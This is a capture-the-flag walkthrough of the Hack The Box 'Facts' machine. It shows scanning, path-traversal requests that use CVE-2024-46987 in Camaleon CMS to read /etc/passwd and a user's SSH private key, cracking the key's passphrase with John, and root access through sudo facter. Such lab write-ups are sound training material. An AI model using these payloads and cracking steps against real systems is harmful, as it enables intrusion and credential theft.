---
title: "HTB Facts: Linux Machine Writeup"
date: 2026-01-31 00:00:00 +0530
categories: [Walkthroughs]
target_type: Machine
os: Linux
difficulty: Easy
tags: [htb, linux, walkthrough, privilege-escalation, lfi, minio, camaleon-cms, cve-2024-46987, ssh-key-cracking, facter, gtfobins, ssh, nmap, rustscan]
description: "HTB Facts Linux machine walkthrough :  enumeration, Camaleon CMS LFI via CVE-2024-46987, SSH key cracking with John, and facter GTFOBins privilege escalation to root."
image:
  path: /assets/img/posts/htb-facts/cover.png
  alt: HTB Facts cover image
---

> Machine: [Facts](https://app.hackthebox.com/machines/Facts) (HTB Linux)
> Notion: [FACTS](https://app.notion.com/p/2f9ce541ac89803a863aff6217929fbd)

## Difficulty: Easy

## Enumeration

### Rustscan

```text
rustscan -a 10.129.19.42 -- -sVC -T4 -A
```

```text
Open 10.129.19.42:22
Open 10.129.19.42:80
```

### Nmap

```text
PORT      STATE SERVICE REASON         VERSION
22/tcp    open  ssh     syn-ack ttl 63 OpenSSH 9.9p1 Ubuntu 3ubuntu3.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 4d:d7:b2:8c:d4:df:57:9c:a4:2f:df:c6:e3:01:29:89 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBNYjzL0v+zbXt5Zvuhd63ZMVGK/8TRBsYpIitcmtFPexgvOxbFiv6VCm9ZzRBGKf0uoNaj69WYzveCNEWxdQUww=
|   256 a3:ad:6b:2f:4a:bf:6f:48:ac:81:b9:45:3f:de:fb:87 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPCNb2NXAGnDBofpLTCGLMyF/N6Xe5LIri/onyTBifIK
80/tcp    open  http    syn-ack ttl 63 nginx 1.26.3 (Ubuntu)
|_http-title: Did not follow redirect to http://facts.htb/
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: nginx/1.26.3 (Ubuntu)
54321/tcp open  http    syn-ack ttl 62 Golang net/http server
|_http-title: Did not follow redirect to http://10.129.19.42:9001
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: MinIO
| fingerprint-strings:
|   FourOhFourRequest:
|     HTTP/1.0 400 Bad Request
|     Accept-Ranges: bytes
|     Content-Length: 303
|     Content-Type: application/xml
|     Server: MinIO
|     Strict-Transport-Security: max-age=31536000; includeSubDomains
|     Vary: Origin
|     X-Amz-Id-2: dd9025bab4ad464b049177c95eb6ebf374d3b3fd1af9251148b658df7ac2e3e8
|     X-Amz-Request-Id: 188FE6AB68942FCF
|     X-Content-Type-Options: nosniff
|     X-Xss-Protection: 1; mode=block
|     Date: Sat, 31 Jan 2026 19:13:22 GMT
|     <?xml version="1.0" encoding="UTF-8"?>
|     <Error><Code>InvalidRequest</Code><Message>Invalid Request (invalid argument)</Message><Resource>/nice ports,/Trinity.txt.bak</Resource><RequestId>188FE6AB68942FCF</RequestId><HostId>dd9025bab4ad464b049177c95eb6ebf374d3b3fd1af9251148b658df7ac2e3e8</HostId></Error>
|   GenericLines, Help, RTSPRequest, SSLSessionReq:
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest:
|     HTTP/1.0 400 Bad Request
|     Accept-Ranges: bytes
|     Content-Length: 276
|     Content-Type: application/xml
|     Server: MinIO
|     Strict-Transport-Security: max-age=31536000; includeSubDomains
|     Vary: Origin
|     X-Amz-Id-2: dd9025bab4ad464b049177c95eb6ebf374d3b3fd1af9251148b658df7ac2e3e8
|     X-Amz-Request-Id: 188FE6A69AE60C39
|     X-Content-Type-Options: nosniff
|     X-Xss-Protection: 1; mode=block
|     Date: Sat, 31 Jan 2026 19:13:01 GMT
|     <?xml version="1.0" encoding="UTF-8"?>
|     <Error><Code>InvalidRequest</Code><Message>Invalid Request (invalid argument)</Message><Resource>/</Resource><RequestId>188FE6A69AE60C39</RequestId><HostId>dd9025bab4ad464b049177c95eb6ebf374d3b3fd1af9251148b658df7ac2e3e8</HostId></Error>
|   HTTPOptions:
|     HTTP/1.0 200 OK
|     Vary: Origin
|     Date: Sat, 31 Jan 2026 19:13:04 GMT
|_    Content-Length: 0
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port54321-TCP:V=7.95%I=7%D=2/1%Time=697E543B%P=x86_64-pc-linux-gnu%r(Ge
SF:nericLines,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20t
SF:ext/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x
SF:20Request")%r(GetRequest,2B0,"HTTP/1\.0\x20400\x20Bad\x20Request\r\nAcc
SF:ept-Ranges:\x20bytes\r\nContent-Length:\x20276\r\nContent-Type:\x20appl
SF:ication/xml\r\nServer:\x20MinIO\r\nStrict-Transport-Security:\x20max-ag
SF:e=31536000;\x20includeSubDomains\r\nVary:\x20Origin\r\nX-Amz-Id-2:\x20d
SF:d9025bab4ad464b049177c95eb6ebf374d3b3fd1af9251148b658df7ac2e3e8\r\nX-Am
SF:z-Request-Id:\x20188FE6A69AE60C39\r\nX-Content-Type-Options:\x20nosniff
SF:\r\nX-Xss-Protection:\x201;\x20mode=block\r\nDate:\x20Sat,\x2031\x20Jan
SF:\x202026\x2019:13:01\x20GMT\r\n\r\n<\?xml\x20version=\"1\.0\"\x20encodi
SF:ng=\"UTF-8\"\?>\n<Error><Code>InvalidRequest</Code><Message>Invalid\x20
SF:Request\x20\(invalid\x20argument\)\Message><Resource>/</Resource><Requ
SF:estId>188FE6A69AE60C39</RequestId><HostId>dd9025bab4ad464b049177c95eb6e
SF:bf374d3b3fd1af9251148b658df7ac2e3e8</HostId></Error>")%r(HTTPOptions,59
SF:,"HTTP/1\.0\x20200\x20OK\r\nVary:\x20Origin\r\nDate:\x20Sat,\x2031\x20J
SF:an\x202026\x2019:13:04\x20GMT\r\nContent-Length:\x200\r\n\r\n")%r(RTSPR
SF:equest,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20text/
SF:plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20Re
SF:quest")%r(Help,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\
SF:x20text/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20B
SF:ad\x20Request")%r(SSLSessionReq,67,"HTTP/1\.1\x20400\x20Bad\x20Request\
SF:r\nContent-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\x20clos
SF:e\r\n\r\n400\x20Bad\x20Request")%r(FourOhFourRequest,2CB,"HTTP/1\.0\x20
SF:400\x20Bad\x20Request\r\nAccept-Ranges:\x20bytes\r\nContent-Length:\x20
SF:303\r\nContent-Type:\x20application/xml\r\nServer:\x20MinIO\r\nStrict-T
SF:ransport-Security:\x20max-age=31536000;\x20includeSubDomains\r\nVary:\x
SF:20Origin\r\nX-Amz-Id-2:\x20dd9025bab4ad464b049177c95eb6ebf374d3b3fd1af9
SF:251148b658df7ac2e3e8\r\nX-Amz-Request-Id:\x20188FE6AB68942FCF\r\nX-Cont
SF:ent-Type-Options:\x20nosniff\r\nX-Xss-Protection:\x201;\x20mode=block\r\n
SF:\nDate:\x20Sat,\x2031\x20Jan\x202026\x2019:13:22\x20GMT\r\n\r\n<\?xml\x
SF:version=\"1\.0\"\x20encoding=\"UTF-8\"\?>\n<Error><Code>InvalidReques
SF:t</Code><Message>Invalid\x20Request\x20\(invalid\x20argument\)\Message
SF:><Resource>/nice\x20ports,/Trinity\.txt\.bak</Resource><RequestId>188FE
SF:6AB68942FCF</RequestId><HostId>dd9025bab4ad464b049177c95eb6ebf374d3b3fd
SF:1af9251148b658df7ac2e3e8</HostId></Error>");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Linux 5.0 (95%), Linux 5.0 - 5.14 (95%), OpenWrt 21.02 (Linux 5.4) (95%), OpenWrt 22.03 (Linux 5.10) (95%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (95%), Linux 4.15 - 5.19 (95%), Linux 2.6.32 (95%), Linux 6.0 (94%), Linux 4.19 (94%), HP P2000 G3 NAS device (93%)
No exact OS matches for host (test conditions non-ideal).
TCP/IP fingerprint:
SCAN(V=7.95%E=4%D=2/1%OT=22%CT=%CU=32093%PV=Y%DS=2%DC=T%G=N%TM=697E546D%P=x86_64-pc-linux-gnu)
SEQ(SP=106%GCD=1%ISR=10A%TI=Z%CI=Z%II=I%TS=A)
SEQ(SP=106%GCD=1%ISR=10C%TI=Z%CI=Z%II=I%TS=A)
OPS(O1=M442ST11NW7%O2=M442ST11NW7%O3=M442NNT11NW7%O4=M442ST11NW7%O5=M442ST11NW7%O6=M442ST11)
WIN(W1=FE88%W2=FE88%W3=FE88%W4=FE88%W5=FE88%W6=FE88)
ECN(R=Y%DF=Y%T=40%W=FAF0%O=M442NNSNW7%CC=Y%Q=)
T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)
T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)
T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)
U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RIPCK=G%RUCK=G%RUCK=G%RUD=G)
IE(R=Y%DFI=N%T=40%CD=S)

Uptime guess: 8.295 days (since Fri Jan 23 17:39:27 2026)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=262 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 80/tcp)
HOP RTT       ADDRESS
1   280.96 ms 10.10.14.1
2   280.70 ms 10.129.19.42
```

## PORT 80

![Facts screenshot 1](/assets/img/posts/htb-facts/facts-01.png)

### Admin panel

![Facts screenshot 2](/assets/img/posts/htb-facts/facts-02.png)

- /admin : > /admin/login

![Facts screenshot 3](/assets/img/posts/htb-facts/facts-03.png)

![Facts screenshot 4](/assets/img/posts/htb-facts/facts-04.png)

![Facts screenshot 5](/assets/img/posts/htb-facts/facts-05.png)

Version `2.9.0`

- Found CVE related to `CVE-2024-46987`
- https://www.cve.org/CVERecord?id=CVE-2024-46987
- Which is affected at **`< 2.8.2`**

[Strobes CVE-2024-46987](https://strobes.co/vi/cve/CVE-2024-46987)

```text
https://<camaleon-host>/admin/media/download_private_file?file=../../../../../../etc/passwd
```

![Facts screenshot 6](/assets/img/posts/htb-facts/facts-06.png)

![Facts screenshot 7](/assets/img/posts/htb-facts/facts-07.png)

```text
/admin/media/download_private_file?file=../../../../../../home/william/user.txt
```

![Facts screenshot 8](/assets/img/posts/htb-facts/facts-08.png)

```text
/admin/media/download_private_file?file=../../../../../../home/trivia/.ssh/id_ed25519
```

![Facts screenshot 9](/assets/img/posts/htb-facts/facts-09.png)

## SSH as trivia

### SSH2JOHN

```text
┌──(kali㉿kali)-[~/htb/facts]
└─$ chmod 600 id_ed25519
┌──(kali㉿kali)-[~/htb/facts]
└─$ ssh -i id_ed25519 trivia@facts.htb
Enter passphrase for key 'id_ed25519':
┌──(kali㉿kali)-[~/htb/facts]
└─$ ssh2john id_ed25519
id_ed25519:$sshng$6$16$fee96028ca9c96a740b1fb75cf2d9b57$290$6f70656e7373682d6b65792d7631000000000a6165733235362d637472000000066263727970740000001800000010fee96028ca9c96a740b1fb75cf2d9b570000001800000001000000330000000b7373682d6564323535313900000020ea2a1717e9e06de6ac2c5cd14a0fb7153b31bf8a4525e16b307be1a3ddae1fe7000000a0627c05dc60909e3c7ef5c047174e9efc51e917b33795ed4c7eca9ba507b71fb8abfa034a5bc6803981d968b322d938100ce42892312bef820612440cf058f7782af087177644f94f70420a9eac6b6a526996850bcee12cf417f3d081640d62e87ca976b89b9f016acf82b3929f5ab2f621b45b6dbe278a7f80e8c7af1e1693f0e608b520eedb5de2c5632ee766350852beacce0825071e0afd499c0d3c3b04ba$24$130
┌──(kali㉿kali)-[~/htb/facts]
└─$ nano hash
┌──(kali㉿kali)-[~/htb/facts]
└─$ john hash --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [RSA/DSA/EC/OPENSSH 32/64])
Cost 1 (KDF/cipher [0=MD5/AES 1=MD5/3DES 2=Bcrypt/AES]) is 2 for all loaded hashes
Cost 2 (iteration count) is 24 for all loaded hashes
Will run 6 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
dragonballz      (id_ed25519)
1g 0:00:02:26 DONE (2026-02-01 01:15) 0.006839g/s 21.99p/s 21.99c/s 21.99C/s grecia..school1
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

### SHELL

```text
┌──(kali㉿kali)-[~/htb/facts]
└─$ ssh -i id_ed25519 trivia@facts.htb
Enter passphrase for key 'id_ed25519':
Last login: Wed Jan 28 16:17:19 UTC 2026 from 10.10.14.4 on ssh
Welcome to Ubuntu 25.04 (GNU/Linux 6.14.0-37-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Sat Jan 31 07:46:28 PM UTC 2026

  System load:           0.8
  Usage of /:            77.8% of 7.28GB
  Memory usage:          19%
  Swap usage:            0%
  Processes:             218
  Users logged in:       1
  IPv4 address for eth0: 10.129.19.42
  IPv6 address for eth0: dead:beef::250:56ff:fe94:829

0 updates can be applied immediately.

trivia@facts:~$
```

```text
trivia@facts:~/privesc$ sudo -l
Matching Defaults entries for trivia on facts:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin,
    use_pty

User trivia may run the following commands on facts:
    (ALL) NOPASSWD: /usr/bin/facter
```

- We can run facter as root user

[GTFOBins facter](https://gtfobins.org/gtfobins/facter/)

```text
trivia@facts:~$ mkdir privesc
trivia@facts:~$ cd privesc
trivia@facts:~/privesc$ nano exploit.rb
trivia@facts:~/privesc$ sudo facter --custom-dir=/home/trivia/privesc x
```

PWNED!